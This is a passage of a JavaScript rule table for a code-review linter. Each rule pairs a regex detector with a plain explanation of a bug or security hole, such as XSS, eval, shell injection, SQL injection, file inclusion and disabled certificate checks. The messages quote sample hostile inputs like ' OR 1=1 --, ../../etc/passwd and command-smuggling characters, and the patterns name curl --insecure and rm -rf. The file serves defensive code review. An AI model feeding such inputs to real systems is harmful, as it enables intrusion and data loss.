    return !new RegExp('hasOwn(?:Property)?(?:\\.call)?\\s*\\(\\s*(?:\\w+\\s*,\\s*)?' + k + '\\s*\\)|\\b(?:setAttribute|setAttributeNS|setProperty)\\s*\\(\\s*(?:[^,()]+,\\s*)?' + k + '\\s*,').test(m); },
    'for…in walks property names as strings (and inherited ones), not array values. For an array use for (const x of list), or for (let i = 0; i < list.length; i++).'],
  ['eval', 'risk', [...JS, 'python', 'php', 'ruby'], (m) => /(?:^|[^\w$.])(?:eval|exec)\s*\(|\bnew\s+Function\s*\(/.test(m),
    'eval/exec runs text as code: if any of that text comes from a user, a URL or a file, they can run anything. Parse the data instead (JSON.parse, a lookup table, ast.literal_eval in Python).'],
  ['inner-html', 'risk', JS, (m, r, x) => /\.(?:innerHTML|outerHTML)\s*\+?=/.test(m) && !constantHtml(x.statement(), x.rawStatement()) && !ESC_CALL.test(wholeBuild(r, x)) && !/DOMPurify|sanitize/i.test(wholeBuild(r, x)) && !builderEscapes(x.statement(), x.all(), x.prev()), // only fixed text, esc called anywhere in the statement (api.esc counts; a build spread over lines escapes on a later line), or handed to (or built by) an escaping HTML builder (card(esc, data); rowHtml defined in this file calling esc)
    'putting a variable into innerHTML lets any HTML in it run (a script tag, an onerror handler): an XSS hole if the text can come from a user. Use textContent, or escape the text first.'],
  ['document-write', 'risk', JS, (m) => /\bdocument\.write(?:ln)?\s*\(/.test(m),
    'document.write wipes the whole page if it runs after loading, and writes raw HTML (XSS risk). Build elements with createElement and textContent.'],
  ['settimeout-string', 'risk', JS, (m) => /\bset(?:Timeout|Interval)\s*\(\s*['"`]/.test(m),
    'a string passed to setTimeout/setInterval is run like eval. Pass a function: setTimeout(() => doThing(), 1000).'],
  ['parseint-radix', 'style', JS, (m) => /\bparseInt\s*\(\s*[^,()]+(?:\([^()]*\))?\s*\)/.test(m),
    'parseInt without a base reads "0x1A" as hex and stops at the first non-digit. Give the base: parseInt(s, 10), or use Number(s).'],
  ['var', 'style', JS, (m) => /^\s*var\s+\w/.test(m),
    'var is visible across the whole function and can be re-declared by mistake. Use const (or let if it changes).'],
  ['debugger', 'bug', JS, (m) => /(?:^|[;{}\s])debugger\s*;?\s*$/.test(m),
    'a debugger statement pauses the page whenever developer tools are open. Remove it before shipping.'],
  ['empty-catch', 'risk', [...JS, 'java', 'csharp', 'php'], (m) => /\bcatch\s*(?:\(\s*(?!_|ignored?\b|unused\b)[^)]*\))?\s*\{\s*\}/.test(m), // catch (_) {} is the usual "ignored on purpose" mark; catch {} (no binding) is not
    'an empty catch hides every error, including real bugs, so failures happen silently. At least log it, or catch only the error you expect.'],
  ['bare-except', 'risk', ['python'], (m) => /^\s*except\s*:/.test(m),
    'a bare except also catches Ctrl+C and typos (NameError), hiding real bugs. Catch the error you expect: except ValueError:'],
  ['except-pass', 'risk', ['python'], (m, r, x) => (/^\s*except\b.*:\s*$/.test(m) && /^\s*pass\s*$/.test(x.next(1))) || /^\s*except\b[^:]*:\s*pass\s*$/.test(m),
    'except … : pass swallows the error silently, so the program carries on with bad data. Log it or handle it.'],
  ['mutable-default', 'bug', ['python'], (m) => /^\s*def\s+\w+\s*\(.*=\s*(?:\[\s*\]|\{\s*\}|set\(\s*\)|list\(\s*\)|dict\(\s*\))\s*[,)]/.test(m),
    'a default of [] or {} is created once and shared by every call, so changes leak between calls. Use None and create it inside: def f(x=None): x = [] if x is None else x'],
  // thin-area probes: list.sort() returns None, [i + 1] inside range(len(…)), counting into a key that is not there yet
  ['sort-none', 'bug', ['python'], (m) => /=\s*[\w.\[\]]+\.sort\s*\(\s*\)/.test(m),
    'sort() sorts the list in place and returns None, so this name ends up None instead of the sorted list. Call items.sort() on its own line, or use sorted(items) when you need a new list.'],
  ['range-next', 'bug', ['python'], (m, r, x) => /\[\s*[A-Za-z_]\w*\s*\+\s*1\s*\]/.test(m) && /\brange\s*\(\s*len\s*\(/.test(x.prev() + '\n' + m) && !/\bif\b.*\+\s*1\s*<\s*len/.test(x.prev()),
    'this reads [i + 1] while range(len(xs)) stops at len(xs) - 1, so the last pass reads one past the end of the list (an off-by-one, out of bounds). Loop over range(len(xs) - 1), or pair neighbours with zip(xs, xs[1:]).'],
  ['dict-add-missing', 'bug', ['python'], (m) => /(\w+)\[([^\]]+)\]\s*=\s*\1\[\2\]\s*\+/.test(m),
    'the first time this key appears, d[k] on the right-hand side does not exist yet, so this raises KeyError. Count from what is there: d[k] = d.get(k, 0) + 1 (or use collections.Counter).'],
  // thin-area probes: removing from the list you are looping over, comparing type(x) with ==
  ['remove-while-iterating', 'bug', ['python'], (m, r, x) => {
    const f = m.match(/^\s*for\s+\w+\s+in\s+([\w.]+)\s*:(.*)$/);
    if (!f) return false;
    const body = f[2] + '\n' + [x.next(1), x.next(2), x.next(3)].join('\n');
    return new RegExp('\\b' + f[1].replace(/\./g, '\\.') + '\\s*\\.\\s*(?:remove|pop|insert|append|clear)\\s*\\(').test(body);
  },
    'changing the list you are looping over skips the item after each change, because the loop moves on while the list shifts under it. Loop over a copy (for u in users[:]:), or build a new list with the ones you keep.'],
  ['type-eq-dict', 'style', ['python'], (m) => /\btype\s*\(\s*[\w.]+\s*\)\s*[=!]=/.test(m),
    'comparing type(x) with == misses subclasses and matches anything that pretends to be that type. Use isinstance(x, dict) (it also takes a tuple of types).'],
  ['is-literal', 'bug', ['python'], (m) => /\bis\s+(?:not\s+)?(?:-?\d|['"])/.test(m),
    '"is" checks whether two things are the same object, not equal values, so it can be False for equal numbers or strings. Use == (keep "is" for None, True and False).'],
  ['eq-none', 'style', ['python'], (m) => /[=!]=\s*None\b/.test(m),
    'compare with None using "is None" / "is not None": == can be overridden by a class and give a wrong answer.'],
  ['range-len', 'style', ['python'], (m) => /\bfor\s+\w+\s+in\s+range\s*\(\s*len\s*\(/.test(m),
    'for i in range(len(x)) is easy to get off by one. Use for item in x, or for i, item in enumerate(x).'],
  ['open-no-with', 'style', ['python'], (m) => /^\s*\w+\s*=\s*open\s*\(/.test(m),
    'a file opened without "with" stays open if anything fails before close(). Use: with open(path) as f:'],
  ['shell-true', 'risk', ['python'], (m) => /\bshell\s*=\s*True\b/.test(m),
    'shell=True runs the command through a shell, so a filename or input with ; or $( ) can run other commands. Pass a list: subprocess.run(["ls", path])'],
  ['unsafe-load', 'risk', ['python'], (m) => /\byaml\.load\s*\((?![^)]*Loader\s*=\s*(?:yaml\.)?SafeLoader)|\bpickle\.loads?\s*\(/.test(m),
    'yaml.load and pickle can run code hidden in the data. Use yaml.safe_load, and only unpickle data you created yourself.'],
  ['os-system-concat', 'risk', ['python'], (m, r) => /\bos\.(?:system|popen)\s*\(/.test(r) && (/['"]\s*\+|\+\s*['"]|\bf['"][^'"]*\{|['"]\s*%\s*[\w(]|\.format\s*\(/.test(r) || /\bos\.(?:system|popen)\s*\(\s*[A-Za-z_]\w*\s*\)/.test(r)),
    'the shell command is built from text: a name or input containing ; or $( ) runs other commands (shell injection). Use subprocess.run with a list, no shell: subprocess.run(["rm", "-rf", path])'],
  ['php-echo-input', 'risk', ['php'], (m, r) => /\b(?:echo|print)\b[^;]*\$_(?:GET|POST|REQUEST|COOKIE|SERVER)\b/.test(r.replace(/\b(?:htmlspecialchars|htmlentities|esc_html|esc_attr|intval|urlencode)\s*\((?:[^()]|\([^()]*\))*\)/g, '')), // each printed value: escaped ones are taken out, any raw one left is flagged
    'request input is printed straight into the page, so a value like <script>…</script> runs in the visitor\'s browser (XSS). Escape it first: echo htmlspecialchars($_GET[\'name\'], ENT_QUOTES, \'UTF-8\');'],
  ['ruby-shell-interp', 'risk', ['ruby'], (m, r) => /(?:\bsystem|\bexec|\bspawn|%x)\s*[(\[{]?\s*"[^"]*#\{|`[^`]*#\{/.test(r),
    'the shell command has a value pasted in with #{}: a value containing ; or $( ) runs other commands (shell injection). Pass the arguments separately: system("ls", dir)'],
  ['assert-check', 'risk', ['python'], (m) => /^\s*assert\b.*(?:admin|auth|permission|allowed|logged_?in|staff|superuser|\brole|owner|\bcan_)/i.test(m),
    'assert is removed when Python runs optimised (python -O), so this check silently disappears and everyone gets through. Use a real check: if not user.is_admin: raise PermissionError()'],
  ['regexp-input', 'risk', JS, (m) => /\bnew\s+RegExp\s*\(\s*(?!['"`/])[A-Za-z_$][\w$.[\]]*\s*[,)]/.test(m),
    'a pattern built from a variable: if it comes from a user, characters like . * ( are read as regex, and a crafted pattern can hang the page (ReDoS). Escape it first: new RegExp(s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"))'],
  ['weak-random', 'risk', ['python', ...JS], (m) => /\b(?:token|password|passwd|secret|nonce|salt|otp|session_?id|api_?key|reset_?code)\w*\s*=.*(?:\brandom\.(?:random|randint|choice|choices|randrange|getrandbits)\s*\(|\bMath\.random\s*\()/i.test(m),
    'random.random and Math.random are predictable, so a token made with them can be guessed. Use secrets.token_urlsafe() in Python, or crypto.randomUUID() / crypto.getRandomValues() in JavaScript.'],
  ['weak-random-jvm', 'risk', ['java', 'kotlin', 'csharp'], (m, r, x) => /(?:\bnew\s+(?:java\.util\.|System\.)?Random\s*\(|(?:^|[=(,:]\s*)(?:kotlin\.random\.)?Random\s*\(\s*\))/.test(m) && /\b(?:token|password|passwd|secret|nonce|salt|otp|session_?id|api_?key|reset_?code)\w*/i.test(x.statement() + ' ' + x.next(1)),
    'java.util.Random (and System.Random) is predictable: anyone who sees a few values can work out the next ones, so tokens, passwords and codes made with it can be guessed. Use SecureRandom (RandomNumberGenerator in C#)'],
  ['c-unsafe-string', 'risk', ['c'], (m) => /\b(?:gets|strcpy|strcat|sprintf)\s*\(/.test(m),
    'gets, strcpy, strcat and sprintf write without checking the size of the buffer, so a long input overflows it (a crash, or a way in for an attacker). Use fgets(buf, sizeof buf, stdin), snprintf, or copy with an explicit length.'],
  ['unwrap', 'risk', ['rust'], (m) => /\.unwrap\s*\(\s*\)/.test(m),
    'unwrap() panics (crashes the program) when the value is None or an Err. Handle it with match / if let, pass it up with ?, or use expect("why this cannot fail").'],
  // thin-area probes: using a value after it was moved, indexing a vec! literal past its end
  ['rust-moved-use', 'bug', ['rust'], (m, r, x) => {
    const k = m.match(/\blet\s+(?:mut\s+)?\w+\s*=\s*([A-Za-z_]\w*)\s*;/);
    if (!k || /^(?:true|false|None|Some|Ok|Err)$/.test(k[1])) return false;
    const scope = x.prev() + '\n' + x.statement();
    const decl = scope.match(new RegExp('\\b' + k[1] + '\\s*=\\s*([^;\\n]+)'));
    if (!decl || !/(?:String::|vec!|Vec::|format!|Box::|HashMap::|HashSet::)|[\w.:]+\.to_(?:string|owned)\(\)/.test(decl[1])) return false;
    const after = m.slice(k.index + k[0].length) + '\n' + [1, 2, 3, 4, 5, 6].map((j) => x.next(j)).join('\n');
    return new RegExp('\\b' + k[1] + '\\b').test(after);
  },
    'the value is moved here, so using it afterwards is an ownership error (a borrow of a moved value): the compiler refuses it. Clone it (let t = s.clone()) or use the new name from here on.'],
  ['rust-literal-index', 'bug', ['rust'], (m, r, x) => {
    const decl = (x.prev() + '\n' + x.statement()).match(/\blet\s+(?:mut\s+)?(\w+)\s*=\s*vec!\s*\[([^\]]*)\]/);
    if (!decl) return false;
    const idx = m.match(new RegExp('\\b' + decl[1] + '\\s*\\[\\s*(\\d+)\\s*\\]'));
    if (!idx) return false;
    const n = decl[2].trim() ? decl[2].split(',').length : 0;
    return +idx[1] >= n;
  },
    'this reads an index past the end of the vector (out of bounds): it panics at run time instead of returning anything. Check the length first, or use v.get(i), which gives None instead of crashing.'],
  ['lock-across-await', 'risk', ['rust'], (m, r, x) => {
    const l = m.search(/\.\s*(?:lock|read|try_lock|write)\s*\(\s*\)/);
    if (l < 0) return false;
    const after = m.slice(l) + '\n' + [x.nextRaw(1), x.nextRaw(2), x.nextRaw(3), x.nextRaw(4)].join('\n');
    return /\.\s*await\b/.test(after) && !/\bdrop\s*\(/.test(after);
  },
    'a lock guard held across an await keeps the lock while this task sleeps and blocks every other task that wants it (and with a std Mutex the future may not even be Send). Copy the data out and drop the guard before awaiting.'],
  ['force-unwrap', 'risk', ['kotlin', 'swift'], (m, r, x) => x.lang === 'kotlin' ? /!!/.test(m) : /[\w)\]]!(?![=!])/.test(m.replace(/!=/g, '')),
    'a force unwrap (!! in Kotlin, ! in Swift) crashes the app when the value is null/nil. Handle the missing case: ?. with ?: in Kotlin, if let / guard let or ?? in Swift.'],
  ['string-eq', 'bug', ['java'], (m) => /[=!]=\s*"|"\s*[=!]=/.test(m),
    'in Java, == on strings checks whether they are the same object, not the same text, so equal strings can compare false. Use "yes".equals(s) (safe when s is null).'],
  ['var-loop-closure', 'bug', JS, (m) => /\bfor\s*\(\s*var\s+\w+[^)]*\)\s*(?:\{[^}]*|[^;{]*)(?:\bset(?:Timeout|Interval)\s*\(|\.addEventListener\s*\(|\.on\w+\s*=|\.then\s*\(|\.push\s*\(\s*(?:function\b|\([^)]*\)\s*=>|\w+\s*=>))/.test(m), // a callback that runs later (a timer, a listener, a promise, one stored for later), inside the loop body; .some/.map/.filter run at once and are fine
    'a var in a for loop is shared by every pass, so callbacks created in the loop all see its final value. Declare it with let: for (let i = 0; …).'],
  ['json-parse-storage', 'bug', JS, (m) => /\bJSON\.parse\s*\(\s*(?:window\.)?(?:localStorage|sessionStorage)\.getItem\s*\(/.test(m) && !/\btry\b/.test(m),
    'JSON.parse throws on text that is not valid JSON (an old format, a hand edit, a half-written save), and that stops the page. Wrap it in try/catch and fall back to a default.'],
  // taught by an extra reviewer (tools/review-learn.mjs, PR #142): saved data that parses but is not a list ({} or null) crashes the array call
  ['json-array-shape', 'bug', JS, (m, r) => /\bJSON\.parse\s*\(\s*(?:(?:window\.)?(?:localStorage|sessionStorage)\.getItem\s*\([^()]*\)\s*(?:\|\|\s*(['"`])\[\]\1\s*)?|[^()]*\|\|\s*(['"`])\[\]\2\s*)\)\s*\.\s*(?:filter|map|forEach|find|findIndex|some|every|reduce|flatMap|includes|slice|concat|join)\s*\(/.test(r) && !/Array\.isArray/.test(r),
    'JSON.parse succeeds on saved text like {} or null, and then the array call throws ("filter is not a function"). Check the shape first: const v = JSON.parse(text); const list = Array.isArray(v) ? v : [];'],
  // taught by an extra reviewer (tools/review-learn.mjs, PR #149): a network command run synchronously with no timeout can hang the whole run
  ['exec-no-timeout', 'style', JS, (m, r) => /\b(?:execFileSync|execSync|spawnSync)\s*\(\s*(['"`])(?:git|gh|curl|wget|ssh|npm|npx)\b(?:[^'"`]*\b(?:push|fetch|pull|clone|ls-remote|api|install)\b)?[^'"`]*\1\s*,\s*(?:\[[^\]]*\b(?:push|fetch|pull|clone|ls-remote|api|install)\b|\.\.\.|\w+\s*,)/.test(r) && !/\btimeout\s*:/.test(r),
    'a git, gh, curl or npm call run synchronously with no timeout waits forever when the network stalls, and so does everything after it (a retry loop never gets to retry). Pass a timeout: execFileSync(cmd, args, { timeout: 120e3 }).'],
  // taught by an extra reviewer (tools/review-learn.mjs, PR #148): a data table with no header cells reads as a grid of unlabeled values to a screen reader
  ['table-no-header', 'style', JS, (m, r, x) => {
    if (!/<table\b/i.test(r) || /<t(?:h|head)\b|role=["']presentation/i.test(r)) return false;
    if (/<\/table>/i.test(r)) return /<td\b/i.test(r); // the whole table on one line (a template string)
    for (let k = 1; k <= 12; k++) { const l = x.nextRaw(k); if (/<t(?:h|head)\b/i.test(l)) return false; if (!l || /<\/table>/i.test(l)) return true; }
    return false; // a long table whose header is out of sight: say nothing
  },
    'this table has no header cells (<th>), so a screen reader reads its values with nothing to say which column they belong to. Add a header row: <thead><tr><th scope="col">Measure</th>…</tr></thead>.'],
  ['busy-loop', 'bug', ['python'], (m, r, x) => /^\s*while\s+(?:True|1)\s*:\s*pass\b/.test(m) || (/^\s*while\s+(?:True|1)\s*:\s*$/.test(m) && /^\s*pass\s*$/.test(x.next(1))),
    'while True: pass spins forever at full speed, using a whole CPU core and never stopping. Wait on something (time.sleep, an event, input) or add a condition that ends the loop.'],
  // a typed array (Float32Array, Uint8Array...) sorts numerically with no compare, so a receiver declared as one just above is not a finding
  ['sort-no-compare', 'style', JS, (m, r, x) => {
    // what is always a list of strings sorts right as text: Object.keys, a directory listing, a split, .map(String), and the same after a .filter, .slice, .reverse or .concat
    // and Object.entries(...) mapped to its keys: .map(([k]) => k) or .map(([k, v]) => k), with .filter/.slice/.reverse/.concat around it
    m = m.replace(/Object\.entries\s*\((?:[^()]|\([^()]*\))*\)(?:\s*\.(?:filter|slice|reverse|concat)\s*\((?:[^()]|\((?:[^()]|\([^()]*\))*\))*\))*\s*\.map\s*\(\s*\(\s*\[\s*([\w$]+)\s*(?:,[^\]]*)?\]\s*\)\s*=>\s*\1\s*\)(?:\s*\.(?:filter|slice|reverse|concat)\s*\((?:[^()]|\((?:[^()]|\([^()]*\))*\))*\))*\s*\.sort\s*\(\s*\)/g, ' ');
    m = m.replace(/(?:Object\.(?:keys|getOwnPropertyNames)\s*\((?:[^()]|\([^()]*\))*\)|\breaddir(?:Sync)?\s*\((?:[^()]|\([^()]*\))*\)|\.split\s*\((?:[^()]|\([^()]*\))*\)|\.map\s*\(\s*String\s*\))(?:\s*\.(?:filter|slice|reverse|concat)\s*\((?:[^()]|\((?:[^()]|\([^()]*\))*\))*\))*\s*\.sort\s*\(\s*\)/g, ' ');
    if (!/\.sort\s*\(\s*\)/.test(m)) return false;
    const recv = /([\w$]+)\s*\.sort\s*\(\s*\)/.exec(m);
    return !(recv && new RegExp('\\b(?:const|let|var)\\s+' + recv[1].replace(/\$/g, '\\$') + '\\s*=\\s*new\\s+(?:Float(?:32|64)|Int(?:8|16|32)|Uint(?:8|16|32)|Uint8Clamped|Big(?:Int|Uint)64)Array\\b').test(x.prev() + '\n' + m));
  },
    'sort() with no compare function sorts as text, so numbers come out wrong: [10, 9, 1] becomes [1, 10, 9]. For numbers pass one: list.sort((a, b) => a - b).'],
  ['indexof-truthy', 'bug', JS, (m) => /\b(?:if|while)\s*\(\s*!?\s*[\w$.[\]]+\.indexOf\s*\([^()]*\)\s*(?:\)|&&|\|\|)/.test(m),
    'indexOf returns -1 when the item is missing (which counts as true) and 0 when it is first (which counts as false), so this check is backwards in both cases. Use list.includes(x), or compare: list.indexOf(x) !== -1.'],
  ['listener-called', 'bug', JS, (m, r) => /\.addEventListener\s*\(/.test(m) && /\.addEventListener\s*\(\s*(['"`])[\w:-]+\1\s*,\s*[\w$.]+\s*\(\s*\)\s*[,)]/.test(r), // handler(): a factory with arguments, makeHandler(1), is fine
    'the handler is called right away (handler()) and its result is what gets attached, so nothing happens on the event. Pass the function itself: addEventListener("click", handler), or wrap it: () => handler(arg).'],
  ['float-equality', 'bug', [...JS, 'python', 'java', 'csharp'], (m, r, x) => { const c = m.replace(/['"`][^'"`]*['"`]/g, '""'); // 1.25, 0.5, 0.75 are exact in binary: == on them alone is safe
    if (!/\d\.\d*[1-9]\d*\s*(?:[-+*/]\s*[\d.]+[^=!<>]*)?[=!]==?|[=!]==?\s*-?\d*\.\d*[1-9]/.test(c)) return false;
    const decs = c.match(/\d*\.\d+/g) || [];
    if (decs.length && decs.every((d) => { const v = Number(d); return [1, 2, 4, 8, 16, 32].some((k) => Number.isInteger(v * k)); })) return false;
    return !x || !roundedOnly(c, x.all()); },
    'decimal numbers are stored in binary, so sums like 0.1 + 0.2 come out as 0.30000000000000004 and an exact == fails. Compare with a small tolerance: Math.abs(a - b) < 1e-9 (math.isclose in Python), or work in whole cents.'],
  ['drop-table', 'risk', ['sql', 'shell', 'code'], (m) => /^\s*(?:DROP\s+(?:TABLE|DATABASE|SCHEMA)\b|TRUNCATE\s+(?:TABLE\s+)?[\w."`[\]]+)/i.test(m),
    'this deletes the table (or database) and every row in it, and there is no undo. Take a backup first, and in a migration say exactly what you mean: DROP TABLE IF EXISTS old_name.'],
  ['comma-join', 'bug', ['sql'], (m, r, x) => /\bFROM\s+[\w."`[\]]+(?:\s+(?:AS\s+)?\w+)?\s*,\s*[\w."`[\]]+/i.test(m) && !/\bWHERE\b|\bON\b/i.test(x.statement()),
    'two tables after FROM with no WHERE pairs every row of one with every row of the other (a cross join): 1,000 × 1,000 rows is a million. Use JOIN … ON a.id = b.a_id.'],
  ['for-ls', 'bug', ['shell'], (m) => /\bfor\s+\w+\s+in\s+(?:\$\(\s*ls\b|`\s*ls\b)/.test(m),
    'looping over the output of ls splits file names with spaces into pieces (and breaks on other odd names). Let the shell list them: for f in *.txt; do echo "$f"; done'],
  ['unquoted-test', 'bug', ['shell'], (m) => /(?:^|[;&|\s])\[\s+\$\{?\w+\}?\s+(?:==?|!=|-eq|-ne|-lt|-gt|-le|-ge)\s/.test(m),
    'an unquoted $variable inside [ ]: if it is empty, the test becomes [ == 1 ] and fails with an error. Quote it: [ "$x" = 1 ] (and use = inside [ ]; == only works in bash).'],
  ['weak-hash', 'risk', ['*'], (m, r) => /\b(?:md5|sha1)\s*\([^)]*(?:pass(?:word|wd)?|\bpw|pwd)\b|createHash\s*\(\s*['"`](?:md5|sha1)['"`]\s*\)\s*\.update\s*\([^)]*(?:pass(?:word|wd)?|\bpw|pwd)\b/i.test(r), // the password must be what is hashed, not just named on the line
    'md5 and sha1 are fast hashes, so a leaked table of password hashes can be cracked in hours. Use a slow password hash: password_hash() in PHP, bcrypt or argon2 in JavaScript, hashlib.scrypt or argon2 in Python.'],
  ['cors-any', 'risk', JS, (m, r, x) => /\borigin\s*:\s*(?:(['"`])\*\1|true\b)/.test(r) && /\bcredentials\s*:\s*true\b/.test(x.object()), // both options in the same { … }, on one line or several
    'CORS that allows any origin together with credentials lets any site make logged-in requests on behalf of your users. List the origins you trust: origin: ["https://app.example.com"].'],
  ['debug-true', 'risk', ['python'], (m) => /\.run\s*\([^)]*\bdebug\s*=\s*True\b|^\s*DEBUG\s*=\s*True\b/.test(m),
    'debug mode shows full error pages, and Flask\'s debugger can run code from the browser. Keep it for your own machine; read it from an environment variable so production runs with it off.'],
  ['jwt-none', 'risk', [...JS, 'python'], (m, r) => /algorithms?\s*[:=]\s*\[?\s*(['"])none\1/i.test(r),
    'accepting the "none" algorithm means a token with no signature passes, so anyone can forge one. List only the algorithm you sign with: algorithms: ["HS256"].'],
  ['go-empty-err', 'bug', ['go'], (m) => /\bif\s+err\s*!=\s*nil\s*\{\s*\}/.test(m),
    'the error is checked and then nothing is done with it, so the program carries on as if the call worked. Return it (return err, or wrap it: fmt.Errorf("reading config: %w", err)) or log it.'],
  // thin-area probes: logging the error and carrying on with the failed result, looping to <= len(…)
  ['go-err-log-continue', 'bug', ['go'], (m, r, x) => {
    if (!/\bif\s+err\s*!=\s*nil\s*\{/.test(m)) return false;
    const st = x.statement(), body = st.split('}')[0] || '';
    if (!/(?:log|fmt)\.\w+\s*\(\s*err\s*\)/.test(body)) return false;
    if (/\breturn\b|\bpanic\s*\(|\bos\.Exit\s*\(|\bcontinue\b|\bbreak\b/.test(body)) return false;
    const rest = st.slice(st.indexOf('}'));
    return !/\bpanic\s*\(|\bos\.Exit\s*\(|\breturn\s+(?:err|nil)\b/.test(rest);
  },
    'the error is logged but the code carries on with the failed result, so the next lines run on empty or half-filled data. Return the error (return err) or stop, instead of continuing with it.'],
  ['len-le-loop', 'bug', ['go'], (m) => /\bfor\b[^{]*<=\s*len\s*\(/.test(m),
    'the loop runs while i <= len(nums), but the length is len(nums) and the last valid index is one less, so the final pass reads out of bounds (an off-by-one that panics). Use i < len(nums).'],
  // thin-area probes: writing to the range value (a copy), wg.Add inside the goroutine
  ['range-value-copy', 'bug', ['go'], (m, r, x) => {
    const names = (m.match(/\bfor\s+([^=]*?)\s*:?=\s*range\s+/) || [])[1];
    if (!names) return false;
    const v = names.split(',').pop().trim();
    if (!/^[A-Za-z_]\w*$/.test(v) || v === '_') return false;
    const body = m.slice(m.search(/\brange\s+/)) + '\n' + [x.next(1), x.next(2), x.next(3)].join('\n');
    return new RegExp('\\b' + v + '\\s*\\.\\s*\\w+\\s*(?:[-+*/]|\\*\\*)?=(?!=)').test(body);
  },
    'the value in a for … := range loop is a copy of the element, so writing to it (it.Price = …, it.Price *= 2) changes the copy and the slice never changes. Use the index: for i := range items { items[i].Price *= 2 }.'],
  ['wg-add-in-goroutine', 'bug', ['go'], (m, r, x) => {
    const a = m.search(/\b\w+\s*\.\s*Add\s*\(\s*\d/);
    if (a < 0) return false;
    const before = x.prev() + '\n' + m.slice(0, a), lastGo = before.lastIndexOf('go func(');
    return lastGo >= 0 && !/}\(\)/.test(before.slice(lastGo));
  },
    'wg.Add(1) inside the goroutine can run after wg.Wait() has already returned, so the wait finishes before the work starts. Raise the counter before the go statement: wg.Add(len(urls)) above the loop.'],
  ['go-race', 'risk', ['go'], (m, r, x) => /\bgo\s+func\s*\([^)]*\)\s*\{[^}]*?\b[\w.]+\s*(?:\+\+|--|[+\-*/]?=(?!=))/.test(x.statement()) && !/\b(?:Lock|RLock|atomic\.|chan\b|<-)/.test(x.statement()),
    'a goroutine changes a variable that other goroutines can also touch, with no lock: a data race, so counts come out wrong at random. Use sync.Mutex, sync/atomic (atomic.AddInt64), or send the change on a channel; go run -race finds these.'],
  ['rails-where-interp', 'risk', ['ruby'], (m, r) => /\.(?:where|find_by_sql|order|having|joins|select|group|pluck|exists\?)\s*\(\s*"[^"]*#\{/.test(r),
    'a value is pasted into the SQL text with #{}: a value like \' OR 1=1 -- changes the query (SQL injection). Pass it separately: where("name = ?", params[:name]), or where(name: params[:name]).'],
  ['requests-no-timeout', 'risk', ['python'], (m, r, x) => /\brequests\.(?:get|post|put|patch|delete|head|request)\s*\(/.test(m) && (!/\btimeout\s*=/.test(x.statement()) || /\btimeout\s*=\s*None\b/.test(x.statement())),
    'requests waits forever by default: if the server never answers, this line hangs the program. Give it a timeout in seconds: requests.get(url, timeout=10).'],
  ['py2-print', 'bug', ['python'], (m, r) => /^\s*print\s+(?:['"]|[A-Za-z_]\w*\s*$)/.test(r),
    'print without parentheses is Python 2: in Python 3 it is a syntax error. Write print("hello").'],
  ['wildcard-import', 'style', ['python'], (m) => /^\s*from\s+[\w.]+\s+import\s+\*/.test(m),
    'import * pulls every name from the module into yours, so it is unclear where a name comes from and one can silently replace another (os.open hides the built-in open). Import the names you use: from os import path, getcwd.'],
  ['null-deref', 'bug', ['java', 'csharp', ...JS], (m) => { const k = m.match(/\b(\w+)\s*=\s*null\s*;(?![^;]*\b\1\s*=)([^;]*;?[^;]*?)\b\1\s*\.\s*\w+/); if (!k) return false;
      // a null check between the two (if (s != null), if (s), s && …, !s || …, s == null || …, s ? … : …) makes the call safe
      const v = k[1].replace(/\$/g, '\\$'); return !new RegExp('\\b' + v + '\\s*!==?\\s*null|\\bnull\\s*!==?\\s*' + v + '\\b|\\bif\\s*\\(\\s*' + v + '\\s*\\)|\\b' + v + '\\s*&&|!\\s*' + v + '\\s*\\|\\||\\b' + v + '\\s*===?\\s*null\\s*\\|\\||\\b' + v + '\\s*\\?(?!\\.)').test(k[2]); },
    'the variable is set to null and then used with a dot, so this line throws (a NullPointerException in Java, a TypeError in JavaScript). Give it a value first, or check: if (s != null).'],
  ['php-include-input', 'risk', ['php'], (m, r) => /\b(?:include|require)(?:_once)?\b\s*\(?[^;]*\$_(?:GET|POST|REQUEST|COOKIE)\b/.test(r),
    'the file to include comes from the request, so a visitor chooses which file runs: ../../etc/passwd to read files, or a URL to run their own code. Map allowed names to files: $pages = ["home" => "home.php"]; include $pages[$_GET["page"]] ?? "home.php";'],
  ['cd-empty-rm', 'risk', ['shell'], (m, r) => { const k = r.match(/\bcd\s+"?\$\{?(\w+)\}?"?\s*(?:&&|;|\n)\s*rm\s+-[a-zA-Z]*r[a-zA-Z]*\s+\*/); return !!k && !new RegExp('\\$\\{' + k[1] + ':\\?').test(r); }, // only a guard on the cd variable itself counts
    'if the variable is empty, cd $dir goes to your home folder and cd "$dir" stays where you are (and with ; even a failed cd carries on), so rm -rf * then deletes everything in that folder. Stop on an empty value and delete by path: rm -rf -- "${dir:?}"/*'],
  ['order-by-rand', 'style', ['sql'], (m) => /\bORDER\s+BY\s+(?:RAND|RANDOM|NEWID)\s*\(\s*\)/i.test(m),
    'ORDER BY RAND() gives every row a random number and sorts the whole table each time, so it gets slow as the table grows. For one random row, pick a random id or offset first (OFFSET floor(random() * count)), or sample with TABLESAMPLE.'],
  ['rust-unsafe', 'risk', ['rust'], (m, r) => /\bunsafe\s*\{/.test(m) && !/\/\/\s*SAFETY:/.test(r),
    'an unsafe block turns off Rust\'s checks: a wrong raw pointer here is undefined behaviour (crashes or silent memory corruption). Keep it as small as possible and write a // SAFETY: comment saying why it holds; prefer a safe API (references, Box, slices) if there is one.'],
  ['verify-false', 'risk', ['python', ...JS], (m) => /\bverify\s*=\s*False\b|rejectUnauthorized\s*:\s*false\b|NODE_TLS_REJECT_UNAUTHORIZED/.test(m),
    'certificate checks are turned off, so anyone on the network can read or change this traffic. Fix the certificate (or point to the right CA bundle) instead.'],
  ['curl-insecure', 'risk', ['shell', 'dockerfile'], (m, r) => /\b(?:curl\b[^|;\n]*\s(?:-[a-zA-Z]*k[a-zA-Z]*|--insecure)(?=\s|$)|wget\b[^|;\n]*\s--no-check-certificate\b)/.test(r),
    '-k (--insecure) turns off the certificate check, so anyone between you and the server can read or change what comes back. Fix the certificate instead, or point curl at it with --cacert'],
  ['docker-latest', 'risk', ['dockerfile'], (m, r, x) => { const k = r.match(/^\s*FROM\s+(?:--platform=\S+\s+)?(\S+)/i); return !!k && !/@sha256:/.test(k[1]) && k[1] !== 'scratch' && !/^\$/.test(k[1]) && (/:latest$/i.test(k[1]) || !/:[^/]+$/.test(k[1])) && !new RegExp('\\bAS\\s+' + k[1].replace(/[^\w.-]/g, '') + '\\s*$', 'im').test(x.prev()); }, // FROM build names an earlier stage, not an image
